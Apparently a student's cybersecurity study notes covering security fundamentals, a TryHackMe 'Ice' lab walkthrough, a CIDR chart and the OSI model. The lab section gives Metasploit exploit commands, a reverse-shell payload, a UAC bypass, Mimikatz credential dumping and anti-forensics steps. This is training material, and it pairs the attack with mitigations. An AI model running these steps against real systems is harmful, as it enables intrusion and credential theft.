# Complete Cybersecurity & Networking Master Notes (Module 1, TryHackMe Ice, Subnetting & OSI Model)

## Table of Contents
* **Part 1: Module 1 — Information Security & Cybersecurity Fundamentals (Videos 1–18)**
  * [Video 1: Information Security vs. Cyber Security](#video-1-information-security-vs-cyber-security)
  * [Video 2: Security Roles & Responsibilities](#video-2-security-roles--responsibilities)
  * [Video 3: Cybersecurity Career Options & Domains](#video-3-cybersecurity-career-options--domains)
  * [Video 4: Fundamental Security Terminology](#video-4-fundamental-security-terminology)
  * [Video 5: Categorization of Cyber Threats](#video-5-categorization-of-cyber-threats)
  * [Video 6: Motives Behind Cyber Attacks](#video-6-motives-behind-cyber-attacks)
  * [Video 7: Advanced Security Definitions & Risk Concepts](#video-7-advanced-security-definitions--risk-concepts)
  * [Video 8: Classification of Hackers](#video-8-classification-of-hackers)
  * [Video 9: Primary Causes of Cyber Attacks](#video-9-primary-causes-of-cyber-attacks)
  * [Video 10: Types and Functions of Security Controls](#video-10-types-and-functions-of-security-controls)
  * [Video 11: Information Security vs. Data Privacy](#video-11-information-security-vs-data-privacy)
  * [Video 12: The Cyber Kill Chain Framework](#video-12-the-cyber-kill-chain-framework)
  * [Video 13: Vulnerability Assessment & Penetration Testing (VAPT)](#video-13-vulnerability-assessment--penetration-testing-vapt)
  * [Video 14: Cybersecurity & Privacy Standards](#video-14-cybersecurity--privacy-standards)
  * [Video 15: PCI DSS (Payment Card Industry Data Security Standard)](#video-15-pci-dss-payment-card-industry-data-security-standard)
  * [Video 16: Deep Dive — ISO 27001 Standard & ISMS Implementation](#video-16-deep-dive--iso-27001-standard--isms-implementation)
  * [Video 17: The MITRE ATT&CK Framework](#video-17-the-mitre-attck-framework)
  * [Video 18: CVE vs. CWE — Vulnerability Databases](#video-18-cve-vs-cwe--vulnerability-databases)
* **Part 2: TryHackMe — Ice Room Complete Guide (Practical + Theory)**
  * [Phases 1–7: Reconnaissance to RDP & Post-Exploitation](#phases-17-reconnaissance-to-rdp--post-exploitation)
  * [Advanced Mechanics & Blue Team Mitigation](#advanced-mechanics--blue-team-mitigation)
* **Part 3: IPv4 Subnetting & CIDR Cheat Sheet**
  * [CIDR Subnetting Chart (/32 to /0), Classful & Reserved Ranges](#cidr-subnetting-chart-32-to-0-classful--reserved-ranges)
* **Part 4: OSI Reference Model & TCP/IP Architecture**
  * [Layered Architecture, 7 OSI Layers, Encapsulation & TCP/IP Mapping](#layered-architecture-7-osi-layers-encapsulation--tcpip-mapping)

---

# Part 1: Module 1 — Information Security & Cybersecurity Fundamentals

## Video 1: Information Security vs. Cyber Security

### 1. Core Definitions
* **Information Security (InfoSec):** The overarching practice of protecting data in **all forms**—including digital data, physical paper records, printed documents, voice conversations, and physical media.
* **Cyber Security:** A **subset of InfoSec** focused specifically on protecting digital data, networks, electronic systems, and digital infrastructure from cyber attacks.

### 2. The Core Principles of Protection (The CIA Triad)
* **Confidentiality:** Data must only be visible and accessible to authorized individuals. Governed by the **Principle of Least Privilege** (users only receive access strictly required for their job duties).
* **Integrity:** Data must remain accurate, trustworthy, and unaltered. If data is modified accidentally or maliciously, the system must detect the change.
* **Availability:** Information and systems must be accessible to authorized users whenever needed. Downtime represents a security failure.

### 3. Business Impact of Security Breaches
* **Operational Impact:** Server or web app downtime (e.g., Ransomware or DDoS) halts employee work and drops productivity to zero.
* **Financial & Legal Impact:**
  * *Contractual:* Service disruptions cause missed deadlines, triggering financial penalty clauses in client contracts.
  * *Regulatory:* Stolen personal or client data leads to lawsuits and regulatory fines reaching millions of dollars.
* **Reputational Damage:** Loss of customer trust drives clients to competitors, causing long-term market share loss.

### 4. The Business Case for Security Teams
Cybersecurity is a **risk-management calculation**: the cost of hiring a dedicated security team and building defenses is a fraction of the cost of regulatory fines, lawsuits, and lost customer trust.

---

## Video 2: Security Roles & Responsibilities

### 1. Security Leadership and Hierarchy
* **ISO / CISO (Information Security Officer / Chief Information Security Officer):** Executive responsible for the organization's overall security posture; reports directly to Top Management (e.g., CEO).
* **Security Professionals:** Security Analysts, Security Engineers, Security Leads, and Security Managers operating under the CISO. (In smaller companies, a single ISO may handle all duties).

### 2. The Three Core Roles of Data Protection
1. **Data Owner:** Understands the business value and criticality of the data and classifies its sensitivity (e.g., Head of HR for HR records; Head of Finance for financial records).
2. **Data Custodian:** Possesses the technical expertise to protect the data by implementing encryption, access controls, and backups (e.g., IT Department / Head of IT).
3. **Asset Owner:** Responsible for the physical or virtual container ("asset") where the data resides (e.g., an employee for an issued laptop; the IT Head for a company server).

### 3. Collaborative Security Synergy
Initiated by the CISO: the **Asset Owner** manages the container, the **Data Owner** determines sensitivity/value, and the **Data Custodian** applies the required technical safeguards.

---

## Video 3: Cybersecurity Career Options & Domains

1. **Security Management:**
   * *Focus:* Strategic planning, implementation, and oversight of the **Information Security Management System (ISMS)**.
   * *Core Activities:* Asset inventories, risk assessments, selecting security controls.
   * *Key Roles:* ISO, CISO.
2. **Security Operations (SecOps):**
   * *Focus:* Tactical, hands-on daily execution of security controls, typically centralized in a **Security Operations Center (SOC)**.
   * *Core Activities:* Operating security tools, vulnerability management, routine penetration testing.
   * *Technologies Managed:* Patch management tools, Firewalls, **IDS/IPS** (Intrusion Detection & Prevention Systems), **DLP** (Data Loss/Leak Prevention), and **SIEM** (Security Information and Event Management).
   * *Key Roles:* Security Analyst, Security Engineer, Security Lead, Security Manager.
3. **Security Assessment & Compliance:**
   * *Focus:* Quality assurance branch verifying that controls, policies, and staff are effective and compliant.
   * *Core Activities:* Security auditing, advanced VAPT, regulatory compliance checks.
   * *Key Roles:* Security Auditor, Lead Auditor, Audit Manager, Compliance Specialist, Compliance Analyst, Compliance Engineer.

---

## Video 4: Fundamental Security Terminology

* **Information Asset:** Anything capable of creating, processing, storing, or transmitting information (laptops, servers, apps, routers/switches, and employees).
* **Vulnerability:** A weakness or flaw in an Information Asset that could be exploited (e.g., missing password, unpatched server, no antivirus).
* **Threat:** Any potential entity, event, or circumstance that could exploit a vulnerability (e.g., hacker, accidental misconfiguration, flood, or fire).
* **Risk:** The potential for loss or damage when a threat exploits a vulnerability (often measured as expected annual financial loss). Risk is **mitigated**, never 100% eliminated.
* **Control (Countermeasure / Safeguard):** Mechanisms implemented to reduce Risk:
  * *Administrative / Documentation:* Policies, standards, operating procedures.
  * *Process / Operational:* Visitor management, IAM (Identity and Access Management), patch management.
  * *Technical / Logical:* Antivirus, Firewalls, IDS/IPS.
  * *Physical:* Security guards, CCTV, backup power, server room HVAC.
* **Attack:** An active attempt to bypass or defeat Security Controls.
* **Breach (Intrusion):** A **successful** attack that bypasses controls and compromises a system or data.
* **Security Incident:** Any event with the potential to violate the CIA Triad. All breaches and attacks are incidents, though incidents can also be non-malicious (e.g., accidental file deletion or hardware crash).

> **The Security Lifecycle Formula:** A **Threat** exploits a **Vulnerability** in an **Asset**, creating **Risk**. **Controls** mitigate that risk. Attempting to bypass controls is an **Attack**; succeeding is a **Breach**. All of these events are **Security Incidents**.

---

## Video 5: Categorization of Cyber Threats

1. **Adversaries (Malicious Intent):** External or internal actors intentionally bypassing controls (individual hackers, cybercriminal syndicates, corporate spies, nation-state actors).
2. **Accidents, Mistakes & Errors (Human Error):** Unintentional employee actions caused by negligence or lack of awareness (e.g., emailing sensitive data to the wrong recipient, losing an unencrypted laptop/USB, running a command that crashes a system).
3. **Structural Threats (System & Equipment Failures):** Failures in supporting IT infrastructure (e.g., failing hard drives, software bugs, power outages, HVAC failures causing server overheating). Primarily impacts **Availability**.
4. **Environmental Threats (External & Natural Events):** Physical environmental disasters and socio-political events (fires, floods, storms, hurricanes, earthquakes, landslides, riots/unrest).

---

## Video 6: Motives Behind Cyber Attacks

1. **Financial Gain (~90% of all cyber attacks):**
   * *Ransomware:* Encrypting critical data and demanding a ransom for the decryption key.
   * *Direct Theft:* Transferring funds directly from bank accounts/financial systems.
   * *Financial Fraud:* Stealing credit/debit card details for unauthorized purchases.
   * *Data Brokering:* Stealing PII and credentials and selling them in bulk on the Deep/Dark Web.
2. **Espionage (Corporate & State):**
   * *Corporate Espionage:* Stealing Intellectual Property (IP), trade secrets, or product designs for market advantage.
   * *State-Sponsored Espionage:* Nation-states stealing military secrets, intelligence, or diplomatic communications.
3. **Cyber Terrorism & Warfare:**
   * *Cyber Terrorism:* Terrorist groups attacking **Critical Infrastructure (CI)** (power grids, water systems, traffic networks, nuclear plants) to cause panic and physical disruption.
   * *Cyber Warfare:* Nation-state digital attacks conducted as an act of war to cripple an adversary's infrastructure or military capabilities.

---

## Video 7: Advanced Security Definitions & Risk Concepts

* **Asset Valuation:** Assigning monetary value to a digital asset during a Risk Assessment—accounting for procurement cost, annual maintenance, and the business value of the data stored on it.
* **NIST SP 800-30:** Global standard published by the U.S. National Institute of Standards and Technology providing a methodology for conducting cyber risk assessments and identifying threats.
* **Exposure vs. Risk:**
  * **Exposure:** Maximum potential loss from a **single** occurrence of a threat exploiting a vulnerability.
  * **Risk:** Total expected loss calculated over an **entire year**:
    $$\text{Risk} = \text{Exposure} \times \text{Annualized Rate of Occurrence (Frequency)}$$
  * *Example:* If a server breach costs `₹100,000` (Exposure) and occurs `3` times per year, `Risk = ₹300,000`.
* **Continuous Monitoring:** Controls must be continuously monitored after deployment to verify effectiveness and identify improvements.

---

## Video 8: Classification of Hackers

* **Black Hat Hackers:** Malicious actors breaking into systems without authorization for financial gain, theft, espionage, or disruption.
* **White Hat Hackers:** Ethical hackers and penetration testers working with explicit authorization to find and patch vulnerabilities.
* **Gray Hat Hackers:** Hack without explicit permission (like Black Hats) but without malicious intent (like White Hats); typically report discovered flaws to the owner, sometimes requesting a bug bounty or fee.
* **Script Kiddies:** Amateurs who use pre-written hacking tools and scripts without understanding the underlying code.
* **Green Hats:** Eager beginners actively learning the technical mechanics of how exploits work.
* **Hacktivists:** Hackers driven by political, ideological, or social justice motives (e.g., *Anonymous*). *(Note: Often mislabeled as Red Hats in informal lectures).*
* **Red Hat Hackers:** Vigilante hackers who aggressively counter-attack Black Hat hackers to destroy their infrastructure. *(Distinct from enterprise **Red Teams**, which are authorized offensive security testers).*
* **Blue Hat Hackers:** External security professionals invited to bug-test software before public launch (e.g., Microsoft's *BlueHat* conference). *(Distinct from enterprise **Blue Teams**, which are internal defensive security analysts).*

---

## Video 9: Primary Causes of Cyber Attacks

1. **Social Engineering Attacks:** Manipulating humans into revealing secrets or taking unsafe actions:
   * *Phishing:* Fraudulent emails.
   * *Vishing (Voice Phishing):* Fraudulent phone calls.
   * *Smishing (SMS Phishing):* Fraudulent text messages.
2. **Misuse of Credentials:** Stealing, buying, or cracking passwords.
   * *Countermeasures (Strong Password Policy):* Minimum 8 characters with uppercase, lowercase, numbers, and symbols; **Account Lockout** after 4–5 failed attempts; **Password History** to prevent reuse; regular password rotation.
3. **Hacking into Systems & Applications:** Direct technical exploitation of software/network flaws.
   * *Countermeasure:* Timely **Patch Management**.
4. **Mistakes & Errors (Human Error):**
   * *Countermeasures:* **Security Awareness** (educating staff to spot threats like phishing) and **Security Training** (teaching secure usage of job-specific systems).

---

## Video 10: Types and Functions of Security Controls

### 1. Classification by Type (Implementation)
* **Administrative Controls:** Policies, standards, procedures, guidelines, visitor management, patch management, and user account management.
* **Physical Controls:** Gates, fences, walls, locks, guards, CCTV, physical alarms, fire suppression, HVAC, and backup generators.
* **Logical (Technical) Controls:** Antivirus, encryption, firewalls, proxies, and IDS/IPS.

### 2. Classification by Function (Intent — Defense-in-Depth Lifecycle)
1. **Deterrent Controls:** Discourage threat actors via warnings without physically blocking them (e.g., Acceptable Use Policy, *"CCTV in Operation"* signs).
2. **Preventive Controls:** Actively block security violations before they happen (e.g., login authentication, firewalls).
3. **Detective Controls:** Identify and alert on active or past breaches (e.g., SIEM, IDS, system monitoring, reviewing CCTV footage).
4. **Recovery Controls:** Restore operations and data after an incident (e.g., offline backups, redundant servers, RAID).

---

## Video 11: Information Security vs. Data Privacy

* **Information Security (Technical Protection):** Protects Confidentiality (e.g., preventing unauthorized bank balance viewing), Integrity (preventing transaction tampering), and Availability (keeping banking portals online).
* **Data Privacy (Ethical & Legal Protection of Personal Data):** Governs how personal data is collected, used, and shared:
  * **PII (Personally Identifiable Information):** Passport numbers, driver's licenses, bank/card details, full names, DOB, physical addresses.
  * **PHI (Personal Health Information):** Medical records, diagnoses, prescriptions.
  * **Educational Records** & **Data of Minors** (strict legal protections).
* **Core Privacy Principles (GDPR / India DPDP Act):**
  1. *Notice & Consent:* Clearly inform users why data is collected.
  2. *Purpose Limitation:* Use data strictly for the stated purpose only.
  3. *Data Security:* Legally protect the CIA of collected personal data.
  4. *User Rights (Access & Erasure):* Users can view, correct, or request deletion of their data.
  5. *Non-Disclosure:* No selling or sharing data with third parties without explicit consent.

---

## Video 12: The Cyber Kill Chain Framework

Developed by **Lockheed Martin**, the Cyber Kill Chain breaks an attack into 7 sequential phases. **Breaking the chain at any single phase stops the entire attack.**

1. **Reconnaissance:** Gathering intelligence on targets (open ports, employee emails, software versions).
2. **Weaponization:** Pairing an exploit with a deliverable payload (e.g., embedding malware inside a PDF).
3. **Delivery:** Transmitting the weapon to the target (e.g., phishing attachment, infected USB).
4. **Exploitation:** Triggering the payload to exploit a system vulnerability.
5. **Installation:** Installing malware/backdoors to establish **persistence** across reboots.
6. **Command and Control (C2):** Opening a covert outbound channel to the attacker's C2 server for remote control.
7. **Actions on Objectives:** Executing the final goal (ransomware encryption, data exfiltration, lateral movement, or launching further attacks).

---

## Video 13: Vulnerability Assessment & Penetration Testing (VAPT)

* **Vulnerability Assessment (VA):** Automated scanning and mapping of known weaknesses to produce a remediation report (points out unlocked doors).
* **Penetration Testing (PT):** Actively exploiting identified vulnerabilities to measure real-world impact and depth of compromise (actually walks through the doors).
* **Knowledge Levels:**
  * **Black Box:** Zero prior internal knowledge; simulates an external attacker.
  * **Gray Box:** Partial internal knowledge (e.g., IP ranges or basic network diagrams).
  * **White Box:** 100% full knowledge and access (source code, architecture, credentials); typically performed by internal security teams.
* **Awareness Levels:**
  * **Blind Testing:** Black Box test where the internal InfoSec team is informed beforehand.
  * **Double-Blind Testing:** Black Box test where the internal InfoSec team is **not** informed, testing real-world incident detection and response.

---

## Video 14: Cybersecurity & Privacy Standards

* **General Information Security Standards:**
  * **ISO 27001:** Most widely adopted global InfoSec standard covering IT Security, Physical Security, and HR Security.
  * **NIST Cybersecurity Framework:** Developed by U.S. NIST; widely adopted globally by commercial enterprises.
* **Privacy & Data-Specific Standards:**
  * **PCI DSS:** Protects credit and debit card payment data.
  * **HIPAA:** Protects Personal Health Information (PHI) and patient medical records.
  * **GDPR:** European Union privacy law governing the protection of EU citizens' personal data worldwide.
* **IT Governance Standard:**
  * **COBIT (Control Objectives for Information and Related Technologies):** IT governance framework focused on aligning IT security and processes with business objectives.

---

## Video 15: PCI DSS (Payment Card Industry Data Security Standard)

* **Laws vs. Regulations:** **Laws** are enacted by national parliaments/legislatures (e.g., GDPR, DPDP Act). **Regulations** are issued by government departments or industry bodies—PCI DSS is a **regulation** created by the PCI Security Standards Council.
* **Protected Data Categories:**
  * **Cardholder Data (CHD):** Primary Account Number (PAN / card number), Cardholder Name, Expiry Date.
  * **Sensitive Authentication Data (SAD):** CVV/CVC security code and PIN.
* **Scope:** Any entity that **stores, processes, or transmits** CHD or SAD—including POS terminals, merchants, e-commerce platforms, ISPs/payment gateways, customer banks, and merchant banks—must comply with PCI DSS.

---

## Video 16: Deep Dive — ISO 27001 Standard & ISMS Implementation

ISO 27001 is the certifiable blueprint for building, implementing, and maintaining an **Information Security Management System (ISMS)**, audited by external Certification Bodies.

* **Revision History:** `2005` (Original) → `2013` (**ISO/IEC 27001:2013**, core modern architecture) → `2017` (minor wording updates to Clause 6.1.3 and Control 8.1).
* **Part A — Main Clauses (0 to 10):**
  * *Clauses 0–3 (Informational):* Clause 0 (Introduction), Clause 1 (Scope—applies to all organizations), Clause 2 (Normative References), Clause 3 (Terms & Definitions via **ISO 27000**).
  * *Clauses 4–10 (Mandatory):* Core management requirements mandatory for certification.
* **Part B — Annex A (Security Controls):**
  * Contains **114 security controls** organized into **14 domains**, each paired with a Control Objective.
  * Organizations select applicable controls based on their **Clause 4 Risk Assessment**.
* **Supporting Standard (ISO 27002):** Provides detailed, step-by-step technical implementation guidance for the controls listed in Annex A.

---

## Video 17: The MITRE ATT&CK Framework

* **Key Industry Clarifications:**
  * **MITRE** is a non-profit organization managing federally funded research centers—its name is **not** an acronym.
  * **NIST** is a separate U.S. government agency, not a division of MITRE.
* **ATT&CK Acronym:** **A**dversarial **T**actics, **T**echniques, **&** **C**ommon **K**nowledge.
* **Difference from Cyber Kill Chain:** Provides a standardized global dictionary and deep technical granularity across hundreds of attack behaviors, whereas the Cyber Kill Chain describes 7 broad phases.
* **Core Terminologies:**
  * **Tactics:** High-level adversarial goals (14 Tactics in the modern Enterprise matrix, including Initial Access, Execution, Persistence, Privilege Escalation, Defense Evasion, Credential Access, Discovery, Lateral Movement, Collection, Command and Control, Impact).
  * **Techniques & Sub-techniques:** Specific technical methods used to achieve a Tactic (Sub-techniques were introduced in 2020, e.g., *Brute Force → Password Spraying*).
  * **TTPs (Tactics, Techniques, and Procedures):** Behavioral patterns tracked by defenders instead of static indicators like IP addresses.
  * **Groups:** Documented profiles of known APT groups and their historical TTPs.

---

## Video 18: CVE vs. CWE — Vulnerability Databases

* **CVE (Common Vulnerabilities and Exposures):** Dictionary of publicly known vulnerabilities in specific software/hardware products (e.g., `CVE-2023-12345`), assigned by **CVE Numbering Authorities (CNAs)** and cataloged at `cve.org`.
* **CWE (Common Weakness Enumeration):** Categorized dictionary of underlying software/hardware design and coding flaws (e.g., `CWE-79` for Cross-Site Scripting), including the **CWE Top 25 Most Dangerous Software Weaknesses**.
* **Scoring System:** Vulnerabilities (CVEs) are scored on severity (`0–10`) using **CVSS (Common Vulnerability Scoring System)**, maintained by **FIRST** *(CWSS exists for weaknesses, but CVSS is the universal industry standard)*.
* **Relationship:** A fundamental **Weakness (`CWE`)** in code/design leads to a specific **Vulnerability (`CVE`)** in a released product.

---

# Part 2: TryHackMe — Ice Room Complete Guide (Practical + Theory)

**Objective:** Exploit a vulnerable Windows 7 SP1 (`x64`) machine (`10.129.178.115`) running Icecast to gain initial access, escalate to `NT AUTHORITY\SYSTEM`, dump credentials via Mimikatz, and enable RDP.

## Phases 1–7: Reconnaissance to RDP & Post-Exploitation

### Phase 1: Reconnaissance & Enumeration
```bash
nmap -Pn -sV -p 8000 10.129.178.115
# If version banner is hidden:
sudo nmap -A -Pn -p 8000 10.129.178.115
```
* **Findings:** Port `8000` is open running **Icecast** streaming media server.
* **Theory:** `-Pn` skips ICMP ping discovery (Windows Firewall drops ping packets by default). When custom servers obscure version banners (*Security through Obscurity*), pivot using the service name.

### Phase 2: Vulnerability Identification
```bash
searchsploit icecast
```
* **Findings:** Icecast `2.0.1` (Windows x86) Header Overwrite (`exploit/windows/http/icecast_header` | **`CVE-2004-1561`** | CVSS `6.4`).
* **Theory:** Buffer Overflow in HTTP header parsing—sending an oversized header overflows adjacent stack memory and overwrites the **EIP (Extended Instruction Pointer)** register, redirecting CPU execution to attacker shellcode for **Remote Code Execution (RCE)**.

### Phase 3: Exploitation (Initial Foothold)
```bash
msfconsole
msf> use exploit/windows/http/icecast_header
msf> set RHOSTS 10.129.178.115
msf> set LHOST <YOUR_KALI_TUN0_IP>
msf> set payload windows/meterpreter/reverse_tcp
msf> exploit
```
* **Findings:** Meterpreter session opened as `Dark-PC\Dark` on Windows 7 Build `7601` SP1 (`x64`).
* **Theory:** Reverse shells bypass inbound firewall rules by connecting outbound to Kali. `windows/meterpreter/reverse_tcp` is a **staged payload** (denoted by `/`) that loads **Meterpreter** entirely in RAM (fileless).

### Phase 4: Privilege Escalation (`Dark` → `NT AUTHORITY\SYSTEM`)
```bash
# 1. Identify local privilege escalation vectors
msf> background
msf> use post/multi/recon/local_exploit_suggester
msf> set SESSION 1
msf> run
# Suggests: exploit/windows/local/bypassuac_eventvwr

# 2. Execute UAC Bypass
msf> use exploit/windows/local/bypassuac_eventvwr
msf> set SESSION 1
msf> set LHOST <YOUR_KALI_TUN0_IP>
msf> run

# 3. Interact with elevated Session 2 and migrate to a SYSTEM process
msf> sessions 2
meterpreter> ps
meterpreter> migrate -N spoolsv.exe
meterpreter> getuid
# Output: NT AUTHORITY\SYSTEM
```
* **Theory:** Even Administrator accounts run with a **Medium Integrity** token under **UAC (User Account Control)**. `eventvwr.exe` auto-elevates to **High Integrity** and is hijacked via registry COM hijacking. Migrating into `spoolsv.exe` elevates the session to **`NT AUTHORITY\SYSTEM`**.

### Phase 5: Looting & Credential Dumping
```bash
meterpreter> load kiwi
meterpreter> creds_all
# Result: Plaintext password for Dark -> Password01!
```
* **Theory:** **LSASS (Local Security Authority Subsystem Service)** caches credentials in RAM to support Single Sign-On (SSO). `Kiwi` (Mimikatz) requires `SYSTEM` privileges to dump LSASS memory. Stealing the `KRBTGT` hash enables **Golden Ticket** attacks (forged Kerberos TGTs valid for up to 10 years).

### Phase 6: Post-Exploitation Commands
* `hashdump`: Dumps local NTLM password hashes from the SAM database on disk.
* `screenshare`: Streams the target's live desktop.
* `record_mic`: Records audio from the target's microphone.
* `timestomp`: Modifies **MACE** (Modified, Accessed, Created, Entry) timestamps for anti-forensics.
* `golden_ticket_create`: Forges a Kerberos Golden Ticket for domain persistence.

### Phase 7: Remote Desktop (RDP) Access
```bash
meterpreter> run post/windows/manage/enable_rdp
# From Kali terminal:
xfreerdp /u:Dark /p:'Password01!' /v:10.129.178.115
```

---

## Advanced Mechanics & Blue Team Mitigation

### 1. Manual Exploitation ("The OSCP Way")
```bash
searchsploit -m windows/remote/568.c
msfvenom -p windows/shell_reverse_tcp LHOST=<KALI_IP> LPORT=4444 -f c
# Replace shellcode in 568.c, compile, and catch with Netcat:
nc -lvnp 4444
```

### 2. Under the Hood: `eventvwr.exe` UAC Bypass & `spoolsv.exe` Migration
* **COM Hijacking:** When `eventvwr.exe` launches with High Integrity, it queries `HKCU\Software\Classes\mscfile\shell\open\command` before falling back to `HKLM`. The exploit creates that missing `HKCU` key pointing to the attacker payload.
* **Why `spoolsv.exe`?** Runs as `NT AUTHORITY\SYSTEM`, exists on virtually all Windows hosts, and automatically restarts if it crashes—preventing shell loss or BSODs.

### 3. Blue Team Defense & Mitigation
* **Patching & EOL:** Upgrade Icecast and migrate off End-of-Life (EOL) Windows 7 to supported Windows 10/11 or Windows Server builds.
* **Network Segmentation:** Isolate public streaming media servers inside a **DMZ** separated from internal Active Directory networks.
* **Credential Protection:** Enable **Windows Credential Guard** (virtualization-based LSASS isolation) and disable plaintext `WDigest` credential caching in the registry.

---

# Part 3: IPv4 Subnetting & CIDR Cheat Sheet

## CIDR Subnetting Chart (`/32` to `/0`), Classful & Reserved Ranges

**Terminology:**
* **CIDR (Classless Inter-Domain Routing):** Replaces legacy classful addressing using `/XX` prefix masks (`0` to `32` bits).
* **VLSM (Variable Length Subnet Mask):** Allows subnets of varying sizes within the same network space.
* **Usable Hosts Formula:** $\text{Usable Hosts} = \text{Total Addresses} - 2$ (subtracting `1` for the **Network/Subnet ID** and `1` for the **Broadcast Address**; e.g., `/24` has `256 - 2 = 254` usable hosts).

### Complete CIDR Reference Table
| CIDR | Subnet Mask | Total Addresses | Wildcard Mask |
| :--- | :--- | :--- | :--- |
| **/32** | `255.255.255.255` | `1` | `0.0.0.0` |
| **/31** | `255.255.255.254` | `2` | `0.0.0.1` |
| **/30** | `255.255.255.252` | `4` | `0.0.0.3` |
| **/29** | `255.255.255.248` | `8` | `0.0.0.7` |
| **/28** | `255.255.255.240` | `16` | `0.0.0.15` |
| **/27** | `255.255.255.224` | `32` | `0.0.0.31` |
| **/26** | `255.255.255.192` | `64` | `0.0.0.63` |
| **/25** | `255.255.255.128` | `128` | `0.0.0.127` |
| **/24** | `255.255.255.0` | `256` | `0.0.0.255` |
| **/23** | `255.255.254.0` | `512` | `0.0.1.255` |
| **/22** | `255.255.252.0` | `1,024` | `0.0.3.255` |
| **/21** | `255.255.248.0` | `2,048` | `0.0.7.255` |
| **/20** | `255.255.240.0` | `4,096` | `0.0.15.255` |
| **/19** | `255.255.224.0` | `8,192` | `0.0.31.255` |
| **/18** | `255.255.192.0` | `16,384` | `0.0.63.255` |
| **/17** | `255.255.128.0` | `32,768` | `0.0.127.255` |
| **/16** | `255.255.0.0` | `65,536` | `0.0.255.255` |
| **/15** | `255.254.0.0` | `131,072` | `0.1.255.255` |
| **/14** | `255.252.0.0` | `262,144` | `0.3.255.255` |
| **/13** | `255.248.0.0` | `524,288` | `0.7.255.255` |
| **/12** | `255.240.0.0` | `1,048,576` | `0.15.255.255` |
| **/11** | `255.224.0.0` | `2,097,152` | `0.31.255.255` |
| **/10** | `255.192.0.0` | `4,194,304` | `0.63.255.255` |
| **/9** | `255.128.0.0` | `8,388,608` | `0.127.255.255` |
| **/8** | `255.0.0.0` | `16,777,216` | `0.255.255.255` |
| **/7** | `254.0.0.0` | `33,554,432` | `1.255.255.255` |
| **/6** | `252.0.0.0` | `67,108,864` | `3.255.255.255` |
| **/5** | `248.0.0.0` | `134,217,728` | `7.255.255.255` |
| **/4** | `240.0.0.0` | `268,435,456` | `15.255.255.255` |
| **/3** | `224.0.0.0` | `536,870,912` | `31.255.255.255` |
| **/2** | `192.0.0.0` | `1,073,741,824` | `63.255.255.255` |
| **/1** | `128.0.0.0` | `2,147,483,648` | `127.255.255.255` |
| **/0** | `0.0.0.0` | `4,294,967,296` | `255.255.255.255` |

### Classful & Reserved IPv4 Address Ranges
* **Class A:** `0.0.0.0` – `127.255.255.255`
* **Class B:** `128.0.0.0` – `191.255.255.255`
* **Class C:** `192.0.0.0` – `223.255.255.255`
* **Class D:** `224.0.0.0` – `239.255.255.255` *(Multicast)*
* **Class E:** `240.0.0.0` – `255.255.255.255` *(Experimental)*
* **RFC 1918 Private Ranges:**
  * `10.0.0.0` – `10.255.255.255` (`/8`)
  * `172.16.0.0` – `172.31.255.255` (`/12`)
  * `192.168.0.0` – `192.168.255.255` (`/16`)
* **Localhost / Loopback:** `127.0.0.0` – `127.255.255.255`

---

# Part 4: OSI Reference Model & TCP/IP Architecture

## Layered Architecture, 7 OSI Layers, Encapsulation & TCP/IP Mapping

### 1. Communication & Layered Architecture
* **History:** ISO established a committee in **1977** and approved the **Open Systems Interconnection (OSI)** reference model as an international standard in **1984**. "Open" denotes the ability to interconnect any two systems conforming to the standard.
* **Benefits of Layering:** Simplifies network design into 7 manageable parts, isolates functions for modular hardware/software upgrades, simplifies debugging, and eases network management.
* **Layer Groups:**
  * **Upper Layers (Layers 7, 6, 5):** Application-oriented services.
  * **Lower Layers (Layers 4, 3, 2, 1):** End-to-end data flow across the network.

### 2. Detailed Breakdown of the 7 OSI Layers

| Layer | Name | Summary Role | Detailed Responsibilities |
| :--- | :--- | :--- | :--- |
| **7** | **Application** | Network Processes to Applications | Highest layer; directly interacts with software applications (file transfer, email, remote login) and provides distributed application management. |
| **6** | **Presentation** | Data Representation | Defines data exchange formats between entities; handles **data compression** and **data encryption (cryptography)**. |
| **5** | **Session** | Interhost Communication | Establishes, manages, and terminates sessions; handles log-on/password validation, **dialogue discipline** (half-duplex or full-duplex), and **checkpointing** (retransmitting from the last checkpoint after a failure). |
| **4** | **Transport** | End-to-End Connections | Ensures reliable, error-free, in-sequence delivery without loss or duplication; supports connection-oriented and connectionless services and **multiplexes** multiple connections over a single channel. |
| **3** | **Network** | Address and Best Path | Logical addressing, optimum path routing, congestion control, **internetworking** across heterogeneous networks, and **packet fragmentation** for different media. |
| **2** | **Data Link** | Access to Media | Breaks data into **frames**, detects frame boundaries, handles errors via **acknowledgment and retransmission**, implements **flow control**, and supports point-to-point/broadcast and simplex/half-duplex/full-duplex modes. |
| **1** | **Physical** | Binary Transmission | Defines mechanical, electrical, functional, and procedural rules for transmitting raw bits over physical media (voltage levels, bit timing, physical data rates, max distances, connectors). |

### 3. OSI in Action: Encapsulation & De-encapsulation
* **Sender (Encapsulation — Top to Bottom):** As data descends from Layer 7 to Layer 1, each layer wraps the data with its own protocol header (and trailer at Layer 2):
  1. **Application / Presentation / Session:** `Upper Layer Data` (**PDU**)
  2. **Transport Layer:** `TCP Header` + `Upper Layer Data` (**Segment**)
  3. **Network Layer:** `IP Header` + `Data` (**Packet**)
  4. **Data Link Layer:** `LLC Header` + `MAC Header` + `Data` + `FCS (Frame Check Sequence)` (**Frame**)
  5. **Physical Layer:** Raw binary stream `0101110101001000010` (**Bits**)
* **Receiver (De-encapsulation — Bottom to Top):** As bits arrive at the destination, each layer strips off its corresponding header/trailer and passes the payload upward to the application.

### 4. OSI Reference Model vs. TCP/IP Conceptual Layers

| OSI Layer | OSI Name | TCP/IP Conceptual Layer | Core TCP/IP Function |
| :--- | :--- | :--- | :--- |
| **7** | Application | **Application Layer** | Application programs using the network |
| **6** | Presentation | *(Merged into Application)* | — |
| **5** | Session | *(Merged into Application)* | — |
| **4** | Transport | **Transport Layer (TCP/UDP)** | End-to-end message transmission, error detection & correction |
| **3** | Network | **Network Layer (IP)** | Datagram handling, routing, and congestion control |
| **2** | Data Link | **Network Interface** *(Data Link)* | Cost-effective, reliable data delivery & physical network access |
| **1** | Physical | **Network Interface** *(Physical)* | Physical transmission media |
